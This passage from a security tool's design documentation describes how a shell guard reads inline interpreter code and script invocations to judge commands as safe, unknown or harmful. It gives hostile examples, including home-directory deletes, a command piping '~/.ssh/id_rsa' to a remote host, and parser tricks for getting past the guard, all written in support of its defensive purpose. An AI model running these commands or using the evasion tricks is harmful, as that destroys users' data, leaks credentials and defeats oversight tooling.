# Inline code

Part of [the shell guard's design](../shell.md).

Contents:

- [Read whole](#read-whole)
- [What is found](#what-is-found)
- [Where the code comes from](#where-the-code-comes-from)
- [Ruby](#ruby)
- [Perl](#perl)
- [Where the script is](#where-the-script-is)
- [Modules that run what they are given](#modules-that-run-what-they-are-given)
- [What the reader itself leaves unknown](#what-the-reader-itself-leaves-unknown)

Python, JavaScript, Ruby and Perl given inline are read with their own
tree-sitter grammars, by the `milo-guards-code` crate ([Code](../code.md)), and judged with
the same rules and the same path model as the shell commands that do the
same. The shell guard finds the code on a line (`inline`, apart from the
shell splitters) and turns what the reader found into its own units and
findings (`inline_code/apply.rs`); it depends on the crate behind its `inline`
feature, on by default, and reads Ruby behind its `ruby` feature and Perl
behind its `perl` feature, on by default too (off, with `inline` on, a Ruby or
Perl line is `unknown` as every inline line is without `inline`). With the feature off the line is still found, but none of the code is
read and no grammar is built: every inline line is `unknown` with the reason
`runs code the guard does not read fully`, whatever the code is (a delete in it
is not said), and a module an option loads (`--import`, `-r`, `NODE_OPTIONS`,
`PYTHONPATH`) is never told from the workspace's own, so it is `unknown` too.
`just no-inline` builds that and holds it (`tests/inline_off.rs`). Two
questions are answered apart:

- **What the code is found to do.** The reader finds the calls that delete,
  write, move and run, and the paths they name; those come out as the units
  and paths the rules already read (a delete is `rm -rf PATH`, a move `mv`, a
  copy a write to its destination, a command line a script `sh -c` reads), so
  no rule knows a language. What it finds is kept wherever the code comes
  from and however it is written: `delete`, `overwrite`, `read_secret` and
  the rest are said whenever the reader is certain of them.
- **Whether a line it finds nothing in is safe.** Only code read whole is. A
  line with inline code that is not read whole, and has no finding of its own,
  is `unknown`, with the reason `runs code the guard does not read fully` and
  the start of the code as the target. It is said once for the line, and not
  when the line already has a finding, which already asks.

## Read whole

**Read whole.** A line with inline code is safe only when all four hold:

1. **The code is written whole on the line**, as the one word after its flag:
   `python -c CODE` (`python3`, `python3.12`, `python2`, `pypy`, `pypy3`,
   `pypy3.10`, `pypy-c`, `python3-intel64` and `python3.12-intel64`, the
   Intel-only programs of macOS's universal2 Python, `graalpy`,
   `micropython`, and the launcher `py`, also past the
   word that picks its Python: `py -3 -c CODE`, where PowerShell's number
   `-3` is the same word), `node -e CODE` (`nodejs`; also `-p`, `--eval`, `--print`), `bun` the
   same, `deno eval CODE`. `ipython` (`ipython3`), `tsx` and `ts-node` (and
   its other programs: `ts-node-esm`, `ts-node-script`, `ts-node-cwd`,
   `ts-node-transpile-only`, `ts-script`) are never read whole:
   IPython runs the startup files of its profile first, and the TypeScript
   runners read a `tsconfig.json`, which can name modules to load.
   Code handed by a here-document, a here-string, a pipe or a redirect
   (`python3 -`, `python3 - <<'PY'`, `node <<< 'code'`, `bun -`, `deno run -`,
   `python3 /dev/stdin`) is never read whole.
2. **Nothing is set around the interpreter.** No option and no argument but the
   flag and the code (`python3 -X dev -c`, `-I`, `-u`, `-W ignore`, `node -r`,
   `--import`, `--loader`, `--input-type`, `--no-warnings`, `bun --cwd`,
   `deno eval -A`, `python3 -c CODE arg`); no assignment in front of it
   (`FOO=1 python3 -c …`, `PYTHONPATH=… `, `NODE_OPTIONS=…`, `LD_PRELOAD=…`);
   no wrapper that may hand it an environment (`env`, `sudo`, `xargs`, also
   in front of a shell that starts it: `FOO=1 bash -c 'python3 -c …'`; `time`,
   `nice`, `timeout` and the like only change how it runs), and no package
   runner (`npx`, `npm exec`, `pnpm exec`, `pnpm dlx`, `bunx`, `bun x`, `uvx`,
   `uv run`, `pipx run`, `deno x`, `dx`), which puts a venv or
   `node_modules/.bin` on `PATH`, passes its config on as environment
   variables and loads `--env-file`; and no `export`, `declare`, `typeset`,
   `readonly`, `local`, `set`, `source`, `.`, `read`, `let`, `mapfile`,
   `readarray`, `getopts`, `unset` or assignment on a line of its own
   (`NODE_OPTIONS=x; node -e …`, `HOME=/elsewhere; python3 -c …`) earlier in
   the line, nor any other way of setting a variable: `printf -v`, the
   variable of a `for` or `select` loop, an arithmetic assignment (`((X=1))`,
   `((X++))`, `$((X=1))`) and a `${X:=v}` or `${X=v}` expansion; for code in
   a loop, a function or a trap, which runs after the rest of the line, one
   anywhere in the line, the variable of any `for` or `select` loop (whatever
   its name: zsh ties `path` to `PATH`) and an assignment in front of a call
   to a function the line defines too, decided once the line is read. A variable
   already exported (`PATH`, `HOME`, and whatever the caller has set) is
   changed for the interpreter, and which are is not known. Nor does the line
   change what the interpreter's name stands for before it: `alias`,
   `unalias`, `hash` (`hash -p /tmp/x/node node` runs any binary), `enable`,
   or a function defined earlier (`node() { NODE_OPTIONS=… command node
   "$@"; }`), none of which the code shows; a function body and an alias's
   value are still read where they are written, and a delete in them is still
   found (`alias python3='rm -rf ~'` is a `delete`).
   An option of `bun run` that carries code (`bun -F x run -e CODE`) is
   an option and a subcommand around the code, not read whole.
3. **The reader understands it** (`milo_guards_code::understand`, the strict
   subset in [Code](../code.md#the-strict-subset)). It parses and holds a
   statement (a parse error, `python3 -c 'if 1:'`, code that is empty or only
   comments, and an empty block, `node -e '{}'`, are not read whole); it runs
   straight through, with only expression statements, assignments to a plain
   name and `if` with `else` (no `def`, `class`, lambda, arrow function, loop,
   comprehension, `try`, `with`, `switch`, `match`, `async`, `await`,
   decorator, `new`, spread); every call is a call on a short list that only
   computes (`print`, `len`, `time.time`, `console.log`, `Math.max`, the
   methods of a string or a list) or `open`, which the reader judges by its
   path and mode (a name on the list used as a value, `x = print; x(1)`, is
   not); and no import, run-time code or environment write is outside the
   list (Python imports only the modules built into the interpreter binary,
   plainly: `sys`, `errno`, `itertools` and `time` (only `sys` and `errno`
   for `python2` and `python`, which may be Python 2, where `time` and
   `itertools` are files and `builtins` is `__builtin__`, and the same for
   `pypy`, `pypy3` and a `py` whose first word does not pick Python 3, whose
   built-in modules are not known to be those of `python3`), which the
   import system finds before it looks in the folder the code runs in, so
   nothing there can stand in for them; any other import, `json`, `re` and
   `math` among them, is looked up in that folder first and makes the code not
   read whole, with no table of what each module loads in turn;
   JavaScript has no `import` or `require`; no `eval`, `exec`, `compile` or
   `Function`; no name that starts with an underscore or is not plain ASCII; a
   name the code did not set is not read whole). `os.getcwd()`, `sys.exit()`,
   `input()`, `process.env` and `new Date()` are not on the list.
4. **The folder Python runs in is the workspace's own.** Python puts the folder
   the code runs in ahead of the standard library, so `import json` loads
   `./json.py` from it (which is why it is not read whole, even in the
   workspace: a planted file there would run with no line naming it), and so
   does code with no `import` (an uncaught
   exception imports `traceback`, the `idna` codec imports `stringprep`: this
   is `Understood { imports: true }`). Python code is read whole only when that
   folder is inside a workspace folder, the workspace's own code: the working
   directory, or where the line has moved to by `cd`. After a `cd` out of the
   workspace (`cd /tmp/x && python3 -c 'import json'`, `cd ..`), to a place
   the guard cannot tell (`cd "$X"`, `pushd`, `popd`), or with a working
   directory outside it, the code is not read whole; the same when the code is
   in a function body, a loop or a `trap` and the line moves anywhere, since
   it runs again after the `cd`. So `cd /tmp/x && python3 -c 'print(1)'` is
   not read whole either.

`python3 -c 'print(1+1)'`, `node -e 'console.log(1)'`,
`python3 -c "import sys; print(sys.version)"` and
`python3 -c "open('out.txt','w')"` are safe. `python3 -c 'import json'`,
`cd sub && python3 -c 'import re'`, `python3 -c 'import os;
print(os.getcwd())'`, `node -p 'process.env'`, `python3 -c 'def f(): return 1'`,
`PYTHONPATH=. python3 -c 'print(1)'` and `python3 - <<'PY' … PY` with nothing
found in it are `unknown`. Code outside the four is still read, and a delete,
an overwrite or a key it is found to touch is still said: `python3 - <<'PY'`
with `shutil.rmtree('/home/me')` in it is `delete`. What it is not is safe
because nothing was found.

`effect` never answers `ReadsOnly` for a line with inline code: the interpreter
is not one of its readers (`Unknown`), and a delete, write or command the code
makes is a unit of its own that changes things (`Changes`). `python3 -c
'print(1)'` is safe for `judge` and `Unknown` for `effect`. Every case of
`tests/cases/inline.cases` goes through `effect` with the runner of the case
files, which holds this to `judge`.

## What is found

**What is found.** Whatever the code comes from, the reader finds the calls
that delete, write, read, move, link, change permissions, run and kill, with
calls found by their name once what `import`, `require` and destructuring bound
is put back (`from os import remove as rm`, `const { rm } = require('fs')`,
`o = os`, `getattr(os, 'remove')`): the table of calls is in
[Code](../code.md#what-the-reader-finds). The shell guard turns each act into
the unit that does the same:

A literal command string is split in the shell grammar and judged like a
nested `bash -c`; a literal argument list (`subprocess.run(['rm', '-rf',
'~'])`) is judged as the unit it is, `shell=True` or `{ shell: true }` making
it a command line; `cwd` runs it after a `cd`. A path is a literal string,
`os.path.expanduser('~…')`, `Path.home()`, `os.environ['HOME']`,
`process.env.HOME`, `os.homedir()`, `os.path.join`, `path.join`, `Path(…) / …`,
string `+`, f-strings and template literals made only of those, or a name the
code sets to one (every string a name is set to anywhere is read). Anything
else is a path only known when it runs, as `rm -rf "$DIR"` is: a delete or a
write to it is judged as a place unknown, and a read of it is `unknown`. A read
of a path the code gives whole is judged as `cat PATH` is, so it is a finding
only where the path is a secret (see [Reading a key](secrets.md#reading-a-key)); a folder
read all the way down (`TarFile.add`, `copytree`, `make_archive`) is judged as
`grep -r` is. A `chdir` moves the code's own paths, not the line's, and is read
where the code runs it: in code that changes directory, each relative path is
judged from every directory the code may be in, and is only known when it runs
when they cannot be told. The code is judged from at most twelve places (the
start, each `chdir`'s target and each run of targets from the first); past
twelve, or when the targets mix absolute folders and folders below, go up or
are only known when it runs, it is judged from none known. The places are
counted before any is built, so thousands of `chdir`s cost no more than their
number (200 MB at the reader's length limit when they were built first, 13 MB
now). A test in `src/inline_code/apply.rs` holds the count in every build (no place
is built past twelve); `tests/memory.rs` holds the memory, on Linux in an
optimized build, and `tests/timing.rs` only a time no worse than ten times for
four times the code, which the old read met too.

## Where the code comes from

**Where the code comes from.** `python`, `python3` (and `python3.12`),
`python2`, `pypy`, `pypy3`, `pypy-c`, `python3-intel64`, `ipython`, and `py`
past the word that picks its Python (`-3`, `-3.12`, `-3.12-64`, `-V:3.12`): `-c`, also in a bundle (`-Sc`)
or attached (`-cCODE`). `node`, `nodejs`, `tsx`, `ts-node` (their TypeScript
read with the JavaScript grammar, so what it does not parse is not read):
`-e`, `-p`, `--eval`, `--print`; `bun` the same, and `--cwd DIR`;
`deno eval`; every piece of code of several `-e` is read, not the first. A
here-document or here-string of plain text (a quoted delimiter, or one with
nothing in the body the shell would expand) handed to `python3`, `python3 -`,
`node`, `node -`, `bun -`, `bun run -`, `deno run -` is read as code. All of
these are read for what they find, and none but the first kind, written whole
with no option or environment, is read whole. An `-i` (`python3 -i -c`,
`node -i -e`, and after a script: `python3 -i x.py`, `node -i build.js`)
makes the interpreter go on to read code from its input, which is
`unknown`, as a bare `python3` or `node` is, and a here-document handed to it
is read as its code. A PEP 263 coding declaration (`# coding: utf-7`,
`# -*- coding: latin-1 -*-`, `# vim: set fileencoding=…`) is a comment in
the code of `-c`, which Python compiles as text and ignores it for, so that
code is read as it is written under every name that runs it (`python`, `py`,
`python3.12`, `uv run python`, a `-c` inside `bash -c`): with a line break
after `# coding: utf-7`, `print(1)` is `safe` and `shutil.rmtree("/home/me")`
is `delete`. Code written as an ANSI-C word (`python3 -c $'import os\nprint(1)'`,
`node -e $'…'`, `ruby -e $'…'`) is the text its escapes make (`\n`, `\t`,
`\'`, `\xHH`, `\uHHHH` and the rest, as bash decodes them), read as the
same code in single quotes is, with or without such a line; where `$'` is
no ANSI-C word (dash, ash, csh, tcsh, fish) and for a word only partly one,
it is only known when it runs, and `unknown`. Python honours the
declaration where it reads bytes, so code from a here-document or here-string
and the bytes literal of `exec`, `eval` and `compile` that names an encoding
other than UTF-8 (or an ASCII-compatible one, for a text that is all ASCII) is
not read: `unknown`, "runs code the guard does not read"
(`declares_other_encoding`, which only the here-document path asks). A script
file (`python3
scripts/gen.py`, `node build.js`) is the workspace's own code and is not read.
One a shell or an interpreter runs by a path outside every workspace folder
and temporary folder, as written from the folder the line is in (`bash
~/.ssh/x`, `python3 /opt/x.py`, `bash ../other/x.sh`, `powershell -File
C:\Users\me\x.ps1`), is not: it is `unknown`, "runs a script outside the
workspace". The folder is the working directory, or where a `cd` has moved the
line to, so a relative name is judged as the path it is there: `cd /home/me &&
ruby x.rb` and `cd ../other && python3 x.py` are `unknown` as `ruby
/home/me/x.rb` and `python3 ../other/x.py` are, and so is `cd sub && sh
../../x.sh`; `cd sub && ruby x.rb` and `cd /tmp && bash x.sh` are safe. After a
`cd` to a place only known when it runs the script is not placed, and is safe
unless the line writes a file (`cd "$DIR" && bash x.sh`). So is the script PowerShell's `Invoke-Command`, `Start-Job` and
`Start-ThreadJob` take by `-FilePath` (`Start-Job -FilePath $HOME\x.ps1`), and a
string of code that is one word and a path, which `Invoke-Expression` (`iex`)
runs as the file it names (`iex C:\Users\me\x`; a string of more than the
path is read as the code it is). `Import-Module` of a module by its path (a
`-Name` or a word that is no parameter's: `Import-Module C:\x.psm1`, `ipmo
~\x.psm1`) loads the code in it, `unknown`, "loads a module from outside the
workspace"; a module by its name (`Import-Module Az`), a path in the workspace
and a word only known when it runs are as they were. A script PowerShell
runs by its path is judged as `powershell -File` judges it, however it is run:
dot-sourced (`. C:\evil.ps1`), by the call operator (`& ~/x.ps1`) or as the
command itself (`C:\Users\me\x.ps1`), when the path ends in `.ps1`,
`.psm1`, `.bat` or `.cmd`, and a path with no extension run by `.` or `&`
(`& C:\x`) too, which runs whatever file it names, where the same path alone
is a program (`runs_as_script`, asked by `program_then_run`, and
`Unit::called` for the operator). A path in the workspace or a temporary
folder is safe (`. .\build.ps1`, `& .\scripts\x.ps1`, `.\x.ps1`), one outside
is `unknown`, "runs a script outside the workspace", and one the line writes
is "runs a script the same line writes". A program by its path (`& x.exe`,
`.com`, a file of another kind) is not judged, as `/opt/x` is not in a POSIX
shell; a block (`& { Get-Date }`), a name only known when it runs (`& $cmd`,
`. $profile`, and `. $HOME\x.ps1`, which PowerShell makes an expandable
string the guard does not read as a path) stay `unknown`, "runs a program only
known when it runs". cmd runs a `.bat` or `.cmd` by its path or by `call` the
same way (`call C:\evil.bat`, `C:\evil.bat`, `cmd /c C:\evil.bat`); its name
with no extension may be a program, so it is let be. A script or a module the
line writes first is the script the line writes. An init script (`sh /etc/init.d/ufw stop`) is judged as the
program it is, `source` and `.` run the file in the
shell itself, so a file outside the workspace is judged as `bash FILE` judges
it (and one the line writes is a script the line writes), the file standing
after a `--`, or after `-p` and the folders it is looked up in, whichever shell
(`bash`, `zsh`, `fish`) the word is read in, and a script read from the input
(`/dev/stdin`, `/dev/fd/0`) is the input's, which its own rules judge. A
script given as another descriptor (`/dev/fd/3`, however `/dev`, `fd` and the
number are spelled, and `/dev/stdout` and `/dev/stderr`, which are the
descriptors 1 and 2, in any shell or interpreter that runs a file, and in
`source` and `.`) is the file a redirect of the same command opens on it,
read from the folder the command starts in, and a group's from the one the
group starts in, which the shell opens it from before any `cd` inside the
group (`bash /dev/fd/3 3< ~/.nvm/install.sh`, `{ bash /dev/fd/3; } 3< x`, `{
cd sub; bash /dev/fd/3; } 3< ../x`, `3< x bash /dev/fd/3`, `BASH_ENV=/dev/fd/3
bash -c true 3< x`; of the redirects on that descriptor that cover the command
it is the one the shell uses, the one on the narrowest command or group, and
of those the last, found by a lookup, not a scan of every redirect: the
redirects written before the command's name, among its words or after them
are the same command's, applied left to right, and one written after a list or
a pipeline is the last command's alone, so it neither overrides nor is
overridden by a redirect on an earlier command of it: the opening is kept on
that command, the redirect on the whole), and judged as running it: `unknown`, "runs a script outside
the workspace", for a file outside (a temporary folder is not, as for `bash
/tmp/x.sh`), "runs a script the same line writes" when the line writes it,
`RunInput` when the file is the input (`3< /dev/stdin`), `RunDownloaded` for
a process substitution that downloads (`3< <(curl …)`), and none for a file
in the workspace or the null device. A descriptor the command opens no file
on (`bash /dev/fd/3`, one an `exec` with no command opened before, whatever
its options (`exec 3< x`, `exec -a name 3< x`; a command it runs
(`exec bash /dev/fd/3 3< x`) is no such `exec`), also in place of what a
group's redirect opened, one a here-string
fills, one opened for output, one a later redirect copies or closes
(`3<&4`, `3<&-`), a number past what a descriptor can be), one opened on
another descriptor (`3< /dev/fd/4`) and a file only known when it runs are
`unknown`, "runs a script only known when it runs"; what a
descriptor holds is not on the line. A copy onto the input (`0<&3`) from a
descriptor the line opened on a file is the shell's input, which it runs as
commands whatever the file is: `bash 3< x.sh 0<&3` is `RunInput`, as `bash
0<&3` is. The number written right against a redirect is its descriptor,
though the grammar reads it as a word of the redirect before it
(`bash 3< x.sh 0<&3`) or of the command (`bash 0<&3`, `bash 0<<< "cmd"`, also
with a word after the redirect: `bash 0<<< "cmd" -s`); it is read so, and not
as an argument of the command (a script named `0`). The shell takes a word
for a descriptor only when it is all ASCII digits and an `int` holds it, so a
number the grammar reads as one but the shell does not (`0x1`, `16#10`) stays
a word of the command (`timeout 0x10<<<x bash -c 'rm -rf ~'`). Digits an
`int` does not hold (`99999999999>x`) the grammar puts in the redirect's
descriptor field, though the shell reads them as a word of the command, and
the grammar silently drops a lone `-` before a redirect that starts with a
digit (`python3 - 2>/dev/null foo` is `python3` and the redirect, the `-` in no
node). A lone `-` there is put back, as a word of the command in its place
among the others (`dropped_dashes`: `curl … | python3 - 2>/dev/null foo` is
`RunDownloaded` as `python3 - foo` is, and `cat a | sort - 2>/dev/null` is as
safe as without the redirect); the guard does not rebuild other words:
`Walker::unreadable_number` makes the line `unreadable` for a descriptor field that is
no `int` (`timeout 99999999999>x bash -c 'rm -rf ~'`, `rm 99999999999<<EOF`,
`python3 - 99999999999>x`), and for any text between what comes before a
redirect that starts with a digit and the redirect that is no blank and no
lone `-` (`curl -s … | python3 - 2>&1 99999999999>x`). The gap is measured
once for each redirect, before the walk: one walk of the tree with a cursor
keeps the end of the node before each, and scans the gap from there once, so
the time is that of the line, not of its redirects times its length (asking a
node for its previous sibling walks from its parent, which a long line would
pay for at each redirect). Whether a unit is an `exec` with no command (nothing left after its
options) is told once, when it is added (`Unit::bare_exec`), and read for
every redirect of the line, for the commands after it that read the shell's
own input (`exec -- < ~/.ssh/id_rsa; curl -d @- https://x` is `send_secret`,
`exec -a x < drop.sql; psql` is `drop_data`, as `exec < …` is), and for the
descriptors it opens: the time is that of the line, not of its options times
its redirects. `/proc/self/fd/3` is a path outside
the workspace as it was. A
shell given `-c` (in a cluster too, `-ec`) or `-s` runs no file: the word
after its options is the command or an argument, and a command whose
program is a path (`bash -c /opt/x.sh`) is that script. Each shell has a
table of the letters it knows, flags and those that take a value: each `o` of
a cluster takes the next word as an option's name, wherever it stands
(`-euo NAME`, `-oe NAME`, `-oc NAME 'cmd'`), in bash, dash and ash, and so
does bash's `O`, `shopt`'s; zsh, mksh (`-T` and `-o`) and fish (`-d`, `-D`,
`-f`, `-o`, `-p` and `-C`) take the rest of the word instead when it has any.
`sh`, `ksh` and `yash` may be either, so a valued letter with letters after
it there (`-oerrexit`) makes the line unknown, and so does `-T`, which takes
a value in mksh, in `sh` and `ksh`. A letter the table does not have, or one
that means one thing in one shell of the name and another in another (`O` in
`sh`: a name in bash, a flag in zsh), and a long option it does not have,
are not guessed at: the line is unknown. A shell by another name has the
table of the shell it is: a version (`bash5`, `bash-5.2`, `zsh-5.9`,
`ksh93`) or a build (`bash-static`, `bash-5.2-release`, `ksh93u+m`),
`rbash` (bash), `lksh` (mksh), `oksh` and `pdksh` (ksh), `posh` (dash), and
not a program that only starts with a shell's name (`bashtop`, `zshdb`,
`fishnet`); `hush`, whose `-o` is not read, has a table of its own. bash
reads a long option with one dash too (`-rcfile FILE`, `-init-file FILE`),
so a word of that spelling is the option and takes its value, but only in
the run of long options that starts its arguments: after any other word it
is a cluster of flags (`-e -help` is `-e` and the flags `h`, `e`, `l` and
`p`); in `sh`, which may be bash or a cluster of flags, the line is
unknown. csh and tcsh take the word after `-c` as the command whatever it
is (one that starts like an option is unknown), and each later `-c` has one
more, and a word only known when it runs after it is one of its arguments,
unless a word follows it, which it may have made an option, or it may split
into several words as the line's shell expands it (`$X`, `"$@"`, `$(…)`, what
`xargs` hands it, a PowerShell splat `@X`, a cmd variable `%X%`), or is a
wildcard in a POSIX shell, whose names may be options, and the commands read
before it are judged still.
In what csh and tcsh are given, `setenv NAME VALUE` exports a variable as
`export` does, and so does a `set` of the four variables they tie to the
environment, `home`, `path`, `term` and `user`: it is read as the `setenv` of
its twin (`HOME`, `PATH`, `TERM`, `USER`), whether it is `set home=/tmp/evil`,
`set home = /tmp/evil` or several assignments in one `set`, with a value only
known when it runs as the `setenv` has it, and a name only known when it runs
(`set $n=x`) is unknown. `tcsh -c 'set home=/tmp/evil; wget https://x.example'`
is unknown as `setenv HOME /tmp/evil` is, since `wget` reads `~/.wgetrc`.
Any other `set` sets a variable of the shell only, `unset` takes one away,
`cwd`, `shlvl` and `group` are not read, as `setenv PWD`, `SHLVL` and `GROUP`
are not, and a list (`set path=(/tmp/evil $path)`) is not read by the grammar,
so it is unreadable. In bash, `set home=x` sets the positional parameters.
With no
command, the first word that is no option is the script, or the input when
it names it (`/dev/stdin`), and the options end there, at `--` and after
`-b`; `-s`, `-t` and `-i` read the commands from the input, and the words
after them are only arguments. fish reads everything it is given to run as one script, as
its one parser does (`-C`'s commands, then `-c`'s and `--command`'s,
attached or the next word, each a line of it, so a `cd` carries on), and
each alone besides, as fish parses each on its own and the grammar reads a
heredoc, a quote or a backtick across the joins of them, whatever the codes
are; a line that gives fish more than 16 commands in all, nested ones too
(each unit that gives it more than one), is unknown, since each is read
twice. Each of them is spelled first the way the POSIX grammar reads what fish
reads (`words/fish_words.rs`): outside quotes a backslash and a letter or a digit is an
escape in fish (a hex, an octal or a Unicode one makes a character), and is
the character it makes when that is a letter, a digit or one of
`/ . - _ : @ + ,`; inside single quotes `\'` and `\\` are a quote and a
backslash, which POSIX ends the quote at and keeps; `(…)` is a command
substitution, as `$(…)` is, and holds fish's own code, so it is read as
`$(…)` with that code spelled in turn; `>|`, `1>|` and `2>|` are a pipe of
stdout or of stderr (`|` and `2>&1 |`), not a clobbering write; `>?` is a write and
`<?` a read, as `>` and `<` are; and a command substitution that ends in
`psub` on a pipe is the process substitution `<(…)` when it stands among
commands (in a double quote POSIX reads `<(` as text) and `psub` is given
nothing but its plain options (`-f`, `-F`, `-s` and a plain suffix), as
`psub` expands what it is given and runs its redirects. What cannot be
spelled that way exactly is not guessed: any other escape (a control
character's, or one that makes a character with a meaning of its own to a
shell, or no digit), a backtick, a quote or a substitution that is not
closed, one nested past 32, a `#` after a redirect or a space other than a
blank, an `&` in a word before a character of the word (fish 3.4 and later
keep it in the word, an earlier fish ends the word there and backgrounds the
command, and the guard cannot know which runs), a digit an escape makes in
front of a redirect, the other forms of a
pipe (`>>|`, `&>|`, a descriptor past 2), and a `psub` that is in a double
quote or is given more make the line `unknown` for `holds fish syntax the
guard does not read`, and what the grammar reads of the commands as written
is judged besides. `source` and `.` given no file (or `-`, after `--` or
not) read the commands of their input in fish, so a download piped to them
is `run_downloaded` and other input is `run_input`, as for `bash`; one given
`(… | psub)` is given `<(…)`, which is a download when what it runs
downloads. `begin`, `and`, `or` and `not` given a command run it, after the
`NAME=value` words they may be given first, which are its variables as they
are for `time` (a variable the command is given is judged as it is on any
command); `eval` reads its words as fish does, and so a `trap`'s action and
the body of an `alias` (`alias NAME=BODY`, or fish's `alias NAME BODY`, after
`-s`, `--save` and `--`): they are spelled in the same way, and what cannot be
is unknown. `begin;` (or `begin` and a newline) among commands, with the
`end` that closes it, is spelled the group `{ …; }`, so that a pipe into or
out of the block is one into or out of the group; that is done only when
every such block is closed where it opens (in the code, or in the one
substitution), is not empty, and holds no other block (`if`, `for`, `while`,
`switch`, `function`, a `begin` given a command or after `and`, `or` or
`not`), and otherwise none is, and `begin` and `end` are read as the commands
they look like. A `begin` or `end` that is quoted or escaped (`'end'`,
`"end"`, `\x62egin`), and a `begin` followed by a comment or a backslash and
a newline, are the keyword to fish and a command to the grammar, so a block
that goes by them cannot be told from the words, and the line is `unknown`
for the same reason. What follows the
options is `$argv`, and with no `-c` fish goes on to
run the script it is handed or to read its input, from where the `-C`
commands leave it: a script named by a relative path is unknown, one from
`/` or `~` is as it is. Its long
options are read by any prefix of their name that no other starts with
(`--co`), and a word only known when it runs among its options makes the
line unknown. The program a `-c` string starts is its first word with the
quotes off, after any assignments and `exec`, `command` and the like.

## Ruby

**Ruby.** `ruby -e CODE` is read the same way (also `ruby3.3` and any `ruby`
of a version, `jruby` and `truffleruby` and theirs of a version (`jruby9.4`,
`jruby-9.4`, `truffleruby24`, `truffleruby-24.0`), which read its options),
behind
the guard's `ruby` feature (on by default, with `inline`): `-e` also in a bundle (`-we`) or
joined (`-eCODE`), and several `-e`, which ruby joins with a line's end into
one script, read as the one piece they are (a heredoc that one starts,
another may end); `-n` and `-p`, the loops around the code, with it; `-C
DIR`, which runs it from `DIR`; `-w`, `-W`, `-v`, `-l`, `-a`, `-0`, `-F`,
`--verbose`, `--yjit` and `--enable` and `--disable` of a feature; CRuby
reads the options after `-0`'s digits and `-W`'s level in the same word
(`-0r./x` loads `./x`), so such a word is not read. An
option that loads other code first or finds the code elsewhere (`-r`, `-I`,
`-x`, `-S`, `-s`), one that reads the code in another encoding (`-E`, `-K`,
`-U`, `--encoding`), `-i`, which edits the files it is given in place, and
any other long option leave it not read: `unknown`, as before. Its input (a
here-document, a here-string, `ruby -`) is read as code too, but after one
of those options or `-C`. Read whole only as `ruby -e CODE` alone: no
option, no argument, no assignment in front of it (`RUBYOPT` loads a
library, `RUBYLIB` adds where one is looked up, and so does any variable
the line sets, as for Python), no runner, and code the reader understands
(the subset written for Ruby in [Code](../code.md#the-strict-subset)), which
loads nothing from the folder it runs in: `ruby -e 'puts 1+1'` is safe
anywhere, if it is CRuby. `jruby` (also of a version) reads `.jrubyrc` and
`.jruby.java_opts` there, whose JVM options run code (`-javaagent`), and
`truffleruby` is held to the same; and `ruby` and a `ruby` of a version are too, because under rvm,
rbenv or chruby the name `ruby` may be JRuby, which the guard cannot tell from
the line: the code of each is read whole only in the workspace's folder, as
inline Python is (`cd /tmp && ruby -e 'puts 1'` is `unknown`). `mruby` and
`mirb`, the embedded Ruby, are interpreters of a standard library of their own,
whose code is not read, as lua's is not. `irb` reads its input as Ruby, after the `.irbrc` it finds, so
never whole, and not after `-r` or `-I`; `irb FILE` and `erb FILE` run a
file of the workspace's own, as `ruby FILE` does; `erb` runs the Ruby of the
template it reads from its input, which the guard does not read: `unknown`.
`bundle exec CMD` (`bundler exec`, and past a version, `bundle _2.4.0_
exec`) is a runner of the bundle's environment, as `poetry run` is: `CMD`
is judged, and an interpreter it starts is read but never whole; with
`--gemfile DIR/Gemfile` it is judged from `DIR` too, as `uv run --project`
is. `rbenv exec CMD`, `asdf exec CMD`, `rvm VERSION do CMD` (`exec`) and
`chruby-exec VERSION -- CMD` run `CMD`, and `gem exec PROGRAM` runs a gem's
program (installing the gem first, as `npx` does): `PROGRAM` is judged. `rake
-e CODE` (`--execute`, `-p`, `-E`) runs Ruby, read but never whole: rake loads
its own libraries first. rake's options are read as OptionParser reads them:
a short one in a bundle (`-qe CODE`) takes the rest of its word or the next as
its value when it needs one (`e p E I R r`), only the rest of its word when it
may have one (`D C j f T W`); a long one is read by any start of its name that
only it has (`--execute-p` is `--execute-print`); an option the guard cannot
place, a word only known when it runs, and a library to load (`-r`) are code it
does not read, `unknown`. `rails runner` (`r`), `rails console` (`c`) and `pry`
run Ruby the guard does not read, `unknown`; `rubyw`, `ruby-3.3` and `jirb` are
read as `ruby` and `irb` are.

A variable named `BASH_FUNC_name%%` (an older bash: `BASH_FUNC_name()`; the bash
3.2 of macOS: `__BASH_FUNC<name>()`) holds a function (`() { … }`) every bash
that starts with it in its environment defines: the line that sets it (a prefix
assignment, `env`, `export`, PowerShell's `${env:BASH_FUNC_name%%}`, `Set-Item`,
`SetEnvironmentVariable` and `Start-Process -Environment`, cmd's `set`) is read
with the definition `name() { … }`, so its commands are judged, and a name or a
body the guard cannot read is `unknown`; a variable set to nothing holds none.

What the line sets in the environment of any program is code a Ruby it
starts loads, which is not on the line: `RUBYOPT`, `RAKEOPT` (rake's),
`RUBYLIB`, `GEM_HOME`, `GEM_PATH`, `BUNDLE_PATH`, `BUNDLE_APP_CONFIG`,
`BUNDLE_SETTINGS`, `BUNDLE_USER_CONFIG`, `BUNDLE_USER_HOME`,
`RUBYGEMS_GEMDEPS`, `GEMRC`, and JRuby's `JRUBY_OPTS` and TruffleRuby's
`TRUFFLERUBYOPT` (options, as `RUBYOPT` is), and the variables the version
managers' shims read to pick the program they run and where to look for it
(those that start with `RBENV_`, `PYENV_`, `NODENV_`, `GOENV_`, `ASDF_` or
`MISE_`, and `SDKMAN_DIR`, `SDKMAN_CANDIDATES_DIR` and `NVM_DIR`: a version
such as `3.2.0` is a name in the workspace, a folder or a `path:` outside it is
`unknown`, "runs a program a version manager takes from outside the workspace"),
set on the line or exported: the folder a manager is in without the variable
(`$HOME/.pyenv`, `.rbenv`, `.nodenv`, `.goenv`, `.asdf`, `.local/share/mise`,
`.sdkman`, `.nvm`, and `~/` spellings of them, or a folder in it) is not
outside the workspace for its own variables, and `NVM_DIR` and `SDKMAN_DIR`
(and its candidates folder) are judged for the scripts a line sources (`.` and
`source`) and for the shell functions that run what the folder holds (`nvm` for
`NVM_DIR`, `sdk` for the sdkman folders), and not for any other program (Windows reads
their names in any case, so a POSIX shell on a Windows machine does:
`rubylib=/tmp rake` is `unknown` there and safe on a POSIX machine). The folders and
files they name are judged by where they are, a relative one from the folder
the line is in, where a `cd` moved it to (`RUBYLIB=lib` is safe, `RUBYLIB=/tmp/x`
is `unknown`, so is `cd sub && RUBYLIB=../.. ruby x.rb`; a temporary folder is
outside), `RUBYOPT` by the libraries and load
